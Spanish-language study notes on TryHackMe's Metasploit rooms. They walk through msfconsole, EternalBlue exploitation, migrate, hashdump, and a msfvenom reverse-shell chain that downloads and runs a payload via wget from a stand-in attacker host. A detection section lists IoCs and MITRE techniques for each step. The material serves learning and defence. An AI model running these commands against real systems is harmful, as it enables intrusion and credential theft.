# TryHackMe — Metasploit (Introduction + Exploitation)

**Fecha:** 3 de diciembre de 2026 · **Ruta:** Cyber Security 101 → Metasploit: Introduction y Metasploit: Exploitation
**Propósito:** usar el Metasploit Framework para el ciclo completo de una intrusión (recon, identificación, explotación, estabilización y post-explotación), con `msfconsole` y `msfvenom`, y entender qué huellas deja cada paso para el lado defensivo.

> Enfoque de aprendizaje y detección (Blue Team). Sin flags ni hashes de las salas; comandos genéricos.

## 1. Diccionario de siglas

| Sigla | Significado |
|---|---|
| MSF | Metasploit Framework |
| RCE | Remote Code Execution (ejecución remota de código) |
| RHOSTS / RPORT | Remote host/port → el objetivo |
| LHOST / LPORT | Local host/port → el atacante (donde escucha la shell) |
| SMB | Server Message Block (compartición de archivos, puerto 445) |
| NTLM / netNTLMv2 | Hash de autenticación de Windows |
| ELF | Executable and Linkable Format (ejecutable de Linux) |
| IoC | Indicator of Compromise (indicador de compromiso) |

## 2. Conceptos base

**El trío fundamental:**
- **Vulnerabilidad** → el fallo del sistema.
- **Exploit** → el código que **aprovecha** el fallo (la ganzúa).
- **Payload** → el código que **corre en el objetivo** tras entrar (shell, Meterpreter). La cerradura mala es la vulnerabilidad; la ganzúa, el exploit; lo que haces adentro, el payload.

**Componentes:** `msfconsole` (la consola), **módulos** (exploits, auxiliary/scanners, payloads, post, encoders, evasion, nops) y **herramientas** (`msfvenom`).

**Payloads single vs staged:** `shell_reverse_tcp` (guion bajo = **single/inline**, autocontenido) vs `shell/reverse_tcp` (slash = **staged**, un stager chico que descarga el resto).

## 3. msfconsole — comandos clave

```
search eternalblue           # buscar módulos (por nombre, CVE, tipo)
use exploit/windows/smb/ms17_010_eternalblue   # entrar al contexto de un módulo
info                         # ficha del módulo (autor, descripción)
show options                 # parámetros requeridos
set RHOSTS 10.10.10.5        # configurar (contexto actual)
setg RHOSTS 10.10.10.5       # configurar GLOBAL (todos los módulos)
unset PAYLOAD                # borrar un parámetro
check                        # verificar vulnerabilidad SIN atacar (si el módulo lo soporta)
exploit   (o run)            # lanzar
back                         # salir del módulo sin cerrar msf
```

**Las variables que confunden:** `R`HOSTS = **R**emote = la víctima; `L`HOST = **L**ocal = tú. En una shell reversa la víctima "llama de vuelta" a tu LHOST.

**Afinar la búsqueda:** `search windows smb` devuelve 400+ resultados (inútil). Afina: `search eternalblue`, `search cve:2017-0144`, `search type:exploit`.

## 4. El ciclo del ataque (la lógica)

1. **Reconocer** — `nmap -sV -Pn <IP>`. ¿Qué servicios/versiones hay? (`-Pn` porque Windows bloquea ICMP y parece "down").
2. **Identificar** — emparejar **servicio + versión** con una vulnerabilidad (SMB en Windows Server 2008/2012 → EternalBlue). Por versión, no por adivinanza.
3. **Verificar** — `check` antes de disparar. Algunos exploits crashean el objetivo.
4. **Explotar** — `set RHOSTS/LHOST` → `exploit`. EternalBlue a veces necesita 2-3 intentos (normal).
5. **Estabilizar** — la sesión es frágil. `getuid` para ver privilegios; `migrate <PID>` a un proceso sano (lsass, winlogon, spoolsv) si los comandos fallan ("Not enough storage").
6. **Post-explotación** — el botín: `search -f flag.txt` + `cat`, y `hashdump` (SAM en Windows) o `post/linux/gather/hashdump` (/etc/shadow en Linux).

## 5. Sesiones

```
sessions            # listar sesiones activas (¡verifica cuál está VIVA!)
sessions -i 2       # interactuar con la sesión 2
background  (o Ctrl+Z)   # mandar la sesión al fondo sin cerrarla
```

## 6. msfvenom — fabricar tu propio payload

Cuando no hay exploit de servicio, **creas** el payload y lo entregas (phishing, subida de archivo, descarga).

```bash
# Linux (.elf)
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<ATACANTE> LPORT=4444 -f elf > shell.elf
# Windows (.exe)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<ATACANTE> LPORT=4444 -f exe > shell.exe
# PHP / ASP / Python: cambiar -p y -f según el objetivo
```

**El flujo completo (msfvenom → handler → sesión):**
1. Crear el payload con `msfvenom` (LHOST = tu IP).
2. Montar el receptor: `use exploit/multi/handler` + `set payload <el mismo>` + `set LHOST/LPORT` (idénticos) + `run`.
3. Servir el archivo: `python3 -m http.server 9000` en el atacante.
4. En la víctima: `wget http://<ATACANTE>:9000/shell.elf`, `chmod +x`, `./shell.elf` (desde `/tmp`, carpeta con permisos).
5. Cazar la shell en el handler → `meterpreter >`.

**Encoders:** NO sirven para evadir antivirus modernos; solo codifican. La evasión real es otra cosa.

## 7. Lectura SOC — qué deja huella (lo importante para defender)

Cada paso de arriba genera **IoCs** que un analista detecta:

- **Escaneo de puertos** → un host tocando muchos puertos; patrones de SYN sin completar.
- **EternalBlue** → firma de ataque a **SMBv1** (SMBv2 buffers, overwrite); el objetivo puede dar BSOD.
- **Shell reversa / Meterpreter** → conexión **saliente** desde la víctima hacia el atacante, clásico al **puerto 4444** (LPORT por defecto de Metasploit). Tráfico a 4444 = sospecha inmediata.
- **`migrate`** → **T1055 (Process Injection)**; un proceso inyectándose en otro (lsass) = alerta.
- **`hashdump`** → **T1003 (OS Credential Dumping)**; lectura de la SAM o `/etc/shadow`, de lo más grave.
- **msfvenom en Linux** → un `.elf` **descargado con wget** y **ejecutado** poco después, más una conexión saliente al atacante. Descarga + ejecución + callback = cadena detectable.
- **NetNTLMv2 / NTLM volcados** → se crackean con John; por eso proteger contraseñas fuertes importa.

## 8. Cómo pensar cuando algo falla (mentalidad de resolución)

- **Lee el error: casi siempre trae la solución.** "Host seems down → try -Pn"; "Did you mean LHOST?"; "Permission denied" (carpeta sin permiso → `/tmp`); "SESSION failed to validate" (la sesión está muerta).
- **Cuestiona tus supuestos.** La IP del lab **cambia al reiniciar** (verifícala en el panel). No asumas qué es el objetivo: **escanea**. La sesión 1 puede estar muerta y la viva ser la 2 (revisa con `sessions`).
- **Dos enemigos recurrentes:** (1) typos en nombres (`O`/`0`/`o`, `smpt`/`smtp`, `thosts`/`rhosts`) → **Tab y copiar/pegar**; (2) estado viejo (IP vieja, sesión muerta) → **verifica lo actual antes de usarlo**.
- **Por qué cada paso:** escanear = saber; mirar versión = elegir el exploit correcto (no spray); `check` = no crashear; `migrate` = sobrevivir; `hashdump` = la llave a más accesos.

## 9. Preguntas de repaso

1. ¿Qué diferencia hay entre RHOSTS y LHOST?
2. ¿Qué hace `check` y por qué conviene usarlo?
3. ¿Cómo eliges entre varios exploits para el mismo servicio?
4. ¿Por qué `nmap` decía "host seems down" y cómo se resuelve?
5. ¿Qué hace `migrate` y cuándo lo necesitas?
6. ¿Qué es el flujo msfvenom → handler → sesión?
7. ¿Qué puerto saliente delata a Metasploit por defecto?
8. Nombra tres IoCs de esta cadena de ataque y su técnica MITRE.

<details>
<summary><strong>Respuestas</strong></summary>

1. RHOSTS = la víctima (remote); LHOST = el atacante (local), adonde vuelve la shell.
2. Verifica si el objetivo es vulnerable sin lanzar el exploit; evita crashear o hacer ruido inútil.
3. Por la **versión** del servicio (banner/`-sV`), emparejándola con el rango que ataca cada exploit.
4. Windows bloquea el ping (ICMP); nmap lo cree muerto. Se resuelve con `-Pn` (sin ping).
5. Traslada la sesión Meterpreter a otro proceso (estable); se necesita cuando la sesión es inestable o va a morir.
6. Crear el payload con msfvenom (LHOST propio) → montar `multi/handler` con el mismo payload/LHOST/LPORT → entregar y ejecutar el payload en la víctima → cazar la shell.
7. El 4444 (LPORT por defecto).
8. Ej.: tráfico al 4444 (reverse shell), `migrate` = T1055 (Process Injection), `hashdump` = T1003 (Credential Dumping). También EternalBlue = explotación de SMBv1 (MS17-010).

</details>
